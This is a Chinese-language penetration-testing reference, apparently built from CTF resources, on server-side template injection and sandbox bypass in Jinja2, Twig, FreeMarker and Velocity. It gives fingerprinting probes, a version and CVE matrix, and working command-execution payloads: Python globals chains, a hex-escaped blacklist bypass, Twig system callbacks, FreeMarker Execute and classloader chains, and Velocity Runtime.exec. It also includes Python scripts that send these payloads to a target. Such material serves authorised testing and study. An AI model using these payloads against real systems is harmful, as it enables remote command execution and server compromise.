---
id: ssti-jinja2-twig-freemarker-bypass
title: "SSTI 沙箱绕过：Jinja2 / Twig / FreeMarker / Velocity"
category: 01-Web
subcategory: ssti
granularity: payload
summary: "四类主流模板引擎的探测、沙箱差异与可改参 RCE Payload 对照"
prerequisites:
  - "能控制模板源码（不是仅把输入作为固定模板的变量值），并已确认服务端引擎"
  - "已判断环境是普通 Environment、应用自定义黑名单，还是启用真实沙箱（SandboxedEnvironment/SandboxExtension/ClassResolver/Uberspector）"
  - "命令执行需对应 OS 权限；盲打需错误回显、时间差或 DNS/HTTP 出网之一"
reliability: medium
tags: [ssti, jinja2, twig, freemarker, velocity, sandbox-bypass, cve-2022-23614, cve-2024-56326, cve-2025-27516, template-injection, filter-bypass, rce]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Template Injection/Python.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Template Injection/PHP.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Template Injection/Java.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/ssti-server-side-template-injection/README.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 引擎 | 探测表达式 | 结果与辨识 | 常见配置 |
|---|---|---|---|
| Jinja2 | `{{7*7}}` / `{{7*'7'}}` | 两者分别得到 `49` / `7777777`（Python 字符串重复） | Flask 默认；裸 `jinja2.Template` 仍有 `lipsum`、`cycler`、`joiner`、`namespace` 等全局对象 |
| Twig | `{{7*7}}` / `{{7*'7'}}` | 两者通常均为 `49`（PHP 数值乘法）；`{{1/0}}` 可触发错误 | PHP 应用；Symfony 中 Twig 版本与 Sandbox 配置决定可达性 |
| FreeMarker | `${7*7}`，兼容 `#{7*7}` / `[=3*3]` | `${7*7}` 返回 `49`；`{{7*7}}` 往往原样输出 | `?new` 受 `TemplateClassResolver` 约束；`?api` 默认关闭 |
| Velocity | `#set($x=7*7)$x` | 返回 `49`；单独 `${7*7}` 在不少配置里原样输出 | `$class` 常见于 VelocityTools ClassTool；可能启用 SecureUberspector |

注意：Jinja2 与 Twig 都用 `{{ }}`；不要把单一 `{{7*7}}` 当成引擎指纹。Jinja2 的 `{{7*'7'}}` 字符串重复、Twig 的数值结果是可靠区分点之一；FreeMarker 的 `#{7*7}`/`[=3*3]` 和 Velocity 的 `#set` 也是独立线索。

| 引擎 / 实际环境 | 可改参 Payload | 版本或配置硬前提 | 结果 |
|---|---|---|---|
| Jinja2，普通 Environment | `{{ lipsum.__globals__['os'].popen('id').read() }}` | 无沙箱；`lipsum` 或 `cycler` 等全局对象存在 | 命令回显 |
| Jinja2，Flask 普通环境 | `{{ config.__class__.from_envvar.__globals__.__builtins__.__import__('os').popen('id').read() }}` | Flask 上下文中有 `config`；未使用 SandboxedEnvironment | 不依赖请求对象也可读配置/执行 |
| Jinja2，仅应用层字符黑名单 | `{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}` | 仅过滤 `_`、`.`、`[`、`]` 等字符；不是 SandboxedEnvironment；Flask `request` 可达 | 绕过朴素 WAF/黑名单 |
| Jinja2，真实 `SandboxedEnvironment` | `{{ lipsum.__globals__['os'].popen('id').read() }}` | 属性访问由沙箱的 `is_safe_attribute` 检查；以下划线开头的属性被拒绝 | 通常抛 `SecurityError`，不可当普通 RCE |
| Jinja2，真实沙箱旧版风险 | `{{ ''|attr('format') }}` | CVE-2025-27516 修复前 `<3.1.6`，可在模板内经 attr 过滤器取得 format；CVE-2024-56326 修复前 `<3.1.5`，需再把引用交给调用它的 filter；实际利用都要有可调用表达式/应用 sink | 版本探针；不能仅凭此式就断言任意命令执行 |
| Twig，无沙箱 | `{{ ['id']|map('system')|join }}` / `{{ ['id']|filter('system') }}` | PHP 函数未被 `disable_functions` 禁用；所用 Twig 版本/配置允许把字符串作为 callable；非沙箱环境下使用 | 命令输出 |
| Twig 1.x，无或宽松沙箱 | `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}` | Twig 1.x 的 `_self.env` 可访问；Twig 2/3 不适用；过滤器策略允许 | 旧版直接执行 |
| Twig，Sandbox + `sort` | `{{ ['id','']|sort('system') }}` | CVE-2022-23614：受影响 `>=2.0.0,<2.14.11` 与 `>=3.0.0,<3.3.8`；`sort` 必须被安全策略允许 | 回调调用任意 PHP 函数 |
| FreeMarker，`?new` 可用 | `<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}` | 未设置 `ALLOWS_NOTHING_RESOLVER`；`?new` 未被屏蔽；`Execute` 类在类路径 | 返回命令输出 |
| FreeMarker，`<2.3.30` 的 resolver 绕过 | 见下方 `classloader` 链 | 仅 `<2.3.30`；模板数据模型中存在任意对象（示例为 `article`）；默认 ObjectWrapper 可访问 | 绕过 `SAFER_RESOLVER` 的 `?new` 限制 |
| FreeMarker，`?api` 配置 | `${object?has_api?c}` / `${object?api.class.name}` | FreeMarker `>=2.3.22` 且 `api_builtin_enabled=true`（默认 false）；ObjectWrapper 支持 `?api` | 可读类资源/构造 SSRF；是否 RCE 取决于可用 Java 对象与静态字段 |
| Velocity，ClassTool 暴露 `$class` | `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")` | `$class` 实际存在（通常为 VelocityTools ClassTool）；Uberspector 未限制反射 | 可执行但需读输出，完整片段见下 |
| Velocity，有任意上下文对象 | `$s.getClass().forName("java.lang.Runtime").getRuntime().exec("id")` | `$s` 为模板上下文对象；`getClass` 方法可反射调用；未被 SecureUberspector 拦截 | 绕过没有 `$class` 的场景 |
| Velocity，SecureUberspector | 无通用对象内省 payload | 启用安全 Introspector 且仅暴露白名单工具；`getClass`/反射方法被限制 | 回到上下文数据泄漏/应用自定义工具审计 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- SSTI 的本质是攻击者能修改“模板源码”；把输入作为 `render_template_string` 的变量值传入并不自动等于模板注入。PDF、邮件、通知、报表预览常是隐藏入口。
- Jinja2 的 `SandboxedEnvironment` 不是简单关键字黑名单：它会在属性查找时检查安全属性，`|attr`、下标、函数对象 `__globals__` 都受约束；应用层过滤 `_`/`__` 的 WAF 可被转义与 `attr` 绕过，但真正的沙箱需要按版本和允许的自定义 filter/function 审计。
- Jinja2 在 3.1.5/3.1.6 之前的 CVE-2024-56326、CVE-2025-27516 都与 `str.format` 的间接引用有关：2025 版可经 attr 过滤器取得 plain `format` 方法，2024 版则需把引用交给会调用它的 filter。两者都要求模板内容可控，先核对 `pip show jinja2` 或锁文件，并确认可用 sink，不要把 PoC 当作所有站点通用 RCE。
- Twig 的 SandboxExtension 以“允许的 tags/filters/functions/methods”白名单工作；CVE-2022-23614 的关键是沙箱模式未强制 `sort` 的 `arrow` 为 Closure，而直接把用户字符串作为回调。补丁版本会拒绝非 Closure；旧 `_self.env` 路线只在 Twig 1.x 一类老环境存在。
- Twig 的 `map/filter/sort` 回调是否接受字符串取决于版本与安全策略；没有沙箱不等于所有 Twig 版本都接受字符串 callable。PHP `disable_functions`、容器 seccomp 或缺少命令解释器仍会挡住最终 RCE。
- FreeMarker 的 `?new` 由 `TemplateClassResolver` 决定：`SAFER_RESOLVER` 拒绝 `Execute`、`ObjectConstructor`、`JythonRuntime`，`ALLOWS_NOTHING_RESOLVER` 拒绝所有类；`<2.3.30` 的经典 classloader 链依赖可访问对象与旧默认成员策略。2.3.30 起默认成员访问收紧，但仍明确不保证可安全执行不可信模板。
- FreeMarker `?api` 不是 `?new` 的等价替代：它要求 `api_builtin_enabled=true`，并受对象包装器支持；可以读取 classpath/URL 或调用暴露的 Java 方法，真正 RCE 需上下文里存在可利用的安装对象（例如公开静态 Gson 字段），前提严格。
- Velocity 的 `$class` 不是 Velocity 语言内建变量，通常来自 VelocityTools `ClassTool` 或应用自定义上下文；只有 `$s.getClass()` 可访问时才能走通用反射。SecureUberspector 会限制反射，真实沙箱下优先检查应用暴露的对象/方法而不是硬套 payload。
- 输出/盲打：Python `popen(...).read()`、FreeMarker `Execute`、Twig `system` 回调均可有回显；无回显时把命令改成 DNS/HTTP 回调或 `sleep`，并在请求超时上留足余量。`Runtime.exec` 的字符串按空格简单分词，复杂 shell 语法需参数数组或显式 `/bin/sh -c`。
- 过滤绕过只针对应用黑名单：Jinja 可用 `\x5f`、`attr`、列表拼接、`request.args`/header 分片；Twig 可用 `map/sort` 回调和十六进制/字符串拼接；FreeMarker 可用 `?lower_abc` 等内置构造字符串。不要把这些当作沙箱绕过证明。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```python
# 无害探测：将 TARGET 与参数名换成实际入口；POST/JSON 入口自行改发送方式
import requests
TARGET, PARAM = "http://TARGET/", "name"
probes = [
    ("jinja-mul", "{{7*'7'}}", "7777777"),
    ("twig-mul", "{{7*'7'}}", "49"),
    ("freemarker", "${7*7}", "49"),
    ("velocity", "#set($x=7*7)$x", "49"),
]
for name, payload, expected in probes:
    r = requests.get(TARGET, params={PARAM: payload}, timeout=10)
    print(name, expected in r.text, r.status_code, len(r.text))
```

```python
# 普通 Environment / 无沙箱时的最小 RCE 验证（替换命令与入口）
import requests
TARGET, PARAM = "http://TARGET/", "name"
payloads = {
    "jinja": "{{ lipsum.__globals__['os'].popen('id').read() }}",
    "twig_map": "{{ ['id']|map('system')|join }}",
    "twig_filter": "{{ ['id']|filter('system') }}",
    "freemarker": '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
}
for k, p in payloads.items():
    r = requests.get(TARGET, params={PARAM: p}, timeout=10)
    print(k, r.status_code, r.text[:300])
```

```twig
{# Twig 沙箱：仅 CVE-2022-23614 受影响版本，且安全策略允许 sort #}
{{ ['id','']|sort('system') }}
```

```freemarker
<#-- FreeMarker <2.3.30；article 可替换为模板上下文中的任意对象 -->
<#assign classloader=article.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

```velocity
# 前提：模板上下文有 VelocityTools ClassTool 暴露的 $class；命令改为无害 canary
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
$str.valueOf($chr.toChars($out.read()))
#end
```

```jinja2
{# 仅在应用只过滤字符、未使用 SandboxedEnvironment 时尝试；逐字段替换为实际可读对象 #}
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 根因 | 直接修法 |
|---|---|---|
| 算术表达式原样返回或返回 `{{7*7}}` | 注入点不是服务端模板源码，或是前端模板/CSTI；也可能被 HTML 转义但表达式被计算 | 用 `{{7*7}}`、`${7*7}`、`#set` 等独立探针确认服务端求值，必要时抓响应体解码后比较 |
| 报 `SecurityError` / `is not allowed in template for security reasons` | 真实 Jinja2 SandboxedEnvironment、Twig SandboxExtension 或 FreeMarker TemplateClassResolver 生效 | 查引擎与锁文件版本、实际安全策略和已允许的 filter/function；不要继续堆普通对象遍历 payload |
| Twig `sort/system` 不执行 | 目标高于修复版本、回调非 Closure 被拒绝、安全策略不允许 `sort`，或 `system` 被禁用 | 对照 CVE-2022-23614 版本区间，检查过滤器白名单和 `disable_functions`；无沙箱时改试 `filter/map` |
| FreeMarker `?new` 被拒但 `?api` 配置未知 | `SAFER_RESOLVER`/`ALLOWS_NOTHING_RESOLVER` 已生效；`?api` 默认关闭且对象包装器可能不支持 | 先发 `${obj?has_api?c}`；若为 false，转查应用自定义方法/可写文件；只有 `<2.3.30` 才试旧 classloader 链 |
| Velocity 的 `$class` 为空或 `getClass` 被拦 | 没有 ClassTool；或 SecureUberspector 限制了反射 | 找模板上下文里的真实对象和工具类；用应用允许的 getter 构造可达路径，或改用已暴露工具的参数注入 |
